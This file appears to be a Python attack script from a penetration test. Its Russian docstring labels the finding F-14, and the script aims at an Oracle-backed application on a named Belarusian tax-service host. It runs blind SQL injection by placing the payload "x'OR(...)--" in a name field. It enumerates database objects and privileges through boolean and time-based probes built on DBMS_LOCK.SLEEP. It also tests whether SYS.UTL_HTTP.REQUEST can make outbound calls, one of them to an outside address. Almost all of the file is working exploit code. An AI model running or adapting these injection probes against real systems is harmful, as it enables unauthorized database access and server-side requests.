"""Кто владеет видимым UTL_HTTP и достижим ли вызов с явным SYS (F-14).

Противоречие предыдущих батарей:

  * пакет `UTL_HTTP` виден в `ALL_ARGUMENTS` — то есть сессия имеет
    привилегию на этот объект;
  * подпрограмма `REQUEST` среди видимых подпрограмм не находится;
  * `ALL_TAB_PRIVS` для `TABLE_NAME='UTL_HTTP'` содержит ровно одну строку —
    `PUBLIC`/`EXECUTE`, но `P.OWNER='SYS'` ложно даже с явным алиасом.

Единственное объяснение, совмещающее всё это: **в схеме приложения есть
собственный пакет с именем `UTL_HTTP`**, и он перекрывает `SYS.UTL_HTTP`
при разрешении имён. Тогда вызов `UTL_HTTP.REQUEST(...)` падает на разборе
(ORA-00904) мгновенно, до сетевого обмена, — а явная квалификация
`SYS.UTL_HTTP.REQUEST(...)` обязана вести себя иначе.

Различение дают:

  * `USER_OBJECTS` — есть ли локальный одноимённый объект;
  * `ALL_OBJECTS` с алиасом — владелец объекта `UTL_HTTP`;
  * число различных `PROCEDURE_NAME` у `PACKAGE_NAME='UTL_HTTP'`;
  * контроль `GET_HASH_VALUE` (подпрограмма `DBMS_UTILITY`) — видны ли
    вообще подпрограммы доступных пакетов;
  * **время ответа**: на «тихом» адресе `192.0.2.1` настоящий вызов
    `UTL_HTTP.REQUEST` обязан висеть до таймаута соединения, а ошибка
    разбора возвращается за доли секунды;
  * `SYS.DBMS_LOCK.SLEEP(6)` — контроль измеримости ожидания.

Запуск: python3 tools/grp/exec_ident.py
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import rows                      # noqa: E402
from rpc import build_frame      # noqa: E402
from jdbc_src import log         # noqa: E402

FIO = 'Тест Тест Тест'
OVERHEAD = 8                      # «x'OR(» + условие + «)--»
MAX_PAYLOAD = 100

PROBES = [
    # --- есть ли локальный одноимённый объект ------------------------------
    ('локальный объект UTL_HTTP в схеме приложения',
     "EXISTS(SELECT 1 FROM USER_OBJECTS WHERE OBJECT_NAME='UTL_HTTP')"),
    ('локальный объект UTL_FILE в схеме приложения',
     "EXISTS(SELECT 1 FROM USER_OBJECTS WHERE OBJECT_NAME='UTL_FILE')"),
    # --- кому принадлежит видимый UTL_HTTP ----------------------------------
    ('в базе есть объект SYS.UTL_HTTP',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS A WHERE A.OBJECT_NAME='UTL_HTTP'"
     " AND A.OWNER='SYS')"),
    ('в базе есть объект SYS.UTL_FILE',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS A WHERE A.OBJECT_NAME='UTL_FILE'"
     " AND A.OWNER='SYS')"),
    ('владелец UTL_HTTP — API_MNS_PORTAL (15 знаков)',
     "LENGTH((SELECT MIN(A.OWNER) FROM ALL_OBJECTS A"
     " WHERE A.OBJECT_NAME='UTL_HTTP'))=15"),
    ('владелец UTL_HTTP — SYS (3 знака)',
     "LENGTH((SELECT MIN(A.OWNER) FROM ALL_OBJECTS A"
     " WHERE A.OBJECT_NAME='UTL_HTTP'))=3"),
    # --- размер видимого пакета ---------------------------------------------
    ('у UTL_HTTP больше 10 подпрограмм',
     "(SELECT COUNT(DISTINCT PROCEDURE_NAME) FROM ALL_ARGUMENTS"
     " WHERE PACKAGE_NAME='UTL_HTTP')>10"),
    ('у UTL_HTTP не больше 10 подпрограмм',
     "(SELECT COUNT(DISTINCT PROCEDURE_NAME) FROM ALL_ARGUMENTS"
     " WHERE PACKAGE_NAME='UTL_HTTP')<=10"),
    # --- видны ли подпрограммы доступных пакетов ----------------------------
    ('контроль: подпрограмма GET_HASH_VALUE видна',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS WHERE PROCEDURE_NAME='GET_HASH_VALUE')"),
    ('подпрограмма REQUEST видна',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS WHERE PROCEDURE_NAME='REQUEST')"),
    ('подпрограмма GET_BODY_CHARS видна',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS WHERE PROCEDURE_NAME='GET_BODY_CHARS')"),
    ('подпрограмма FOPEN видна',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS WHERE PROCEDURE_NAME='FOPEN')"),
    # --- квалифицированный вызов: доходит ли до сети ------------------------
    ('SYS.UTL_HTTP.REQUEST на тихий адрес (тайминг)',
     "SYS.UTL_HTTP.REQUEST('http://192.0.2.1:80/') IS NOT NULL"),
    ('SYS.UTL_HTTP.REQUEST к аудируемому хосту, код 200',
     "SYS.UTL_HTTP.REQUEST('http://grp.nalog.gov.by:80/')=200"),
    ('SYS.UTL_HTTP.REQUEST к аудируемому хосту, код 301',
     "SYS.UTL_HTTP.REQUEST('http://grp.nalog.gov.by:80/')=301"),
    ('контроль ожидания: SYS.DBMS_LOCK.SLEEP(6)=1',
     "SYS.DBMS_LOCK.SLEEP(6)=1"),
    ('длина литерала SYS.UTL_HTTP (12 знаков)',
     "LENGTH('SYS.UTL_HTTP')=12"),
]


def raw(cond):
    """Сырое тело ответа и время — так видна разница «ошибка» и «ложь»."""
    payload = "x'OR(%s)--" % cond
    size = len(payload.encode('utf-8'))
    if size > MAX_PAYLOAD:
        return None, 0.0, 'нагрузка %d B' % size
    started = time.time()
    try:
        st, data, _elapsed = rows.post(build_frame(FIO, payload), timeout=180)
    except Exception as exc:  # noqa: BLE001
        return None, round(time.time() - started, 1), str(exc)[:70]
    return data.decode('utf8', 'replace'), round(time.time() - started, 1), \
        'HTTP %d' % st


def classify(text):
    if text is None:
        return 'нет ответа'
    if '//OK[' in text:
        return 'ИСТИНА'
    if 'ActionException' in text:
        return 'ЛОЖЬ/ОШИБКА'
    if '//EX[' in text:
        return 'ОШИБКА'
    return 'непознанно'


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('Ложь и ошибка Oracle неразличимы: приложение отдаёт их '
                 'одинаково. Различить разбор (ORA-00904, мгновенно) и '
                 'сетевой вызов (виснет до таймаута) можно только по '
                 'времени ответа.'),
        'probes': [],
    }
    out = os.path.join(os.path.dirname(os.path.dirname(
        os.path.dirname(os.path.abspath(__file__)))),
        'data', 'grp', 'exec_ident.json')

    def save():
        with open(out, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    for title, cond in PROBES:
        size = len(cond.encode('utf-8'))
        if size + OVERHEAD > MAX_PAYLOAD:
            log('%-52s условие не помещается (%d B)' % (title, size))
            state['probes'].append({'probe': title, 'result': 'не помещается'})
            save()
            continue
        text, elapsed, note = raw(cond)
        state['probes'].append({
            'probe': title,
            'result': classify(text),
            'seconds': elapsed,
            'http': note,
        })
        log('%-52s %-11s %6.1f с  %s' % (title, classify(text), elapsed, note))
        save()
    log('записано: %s' % out)


if __name__ == '__main__':
    main()
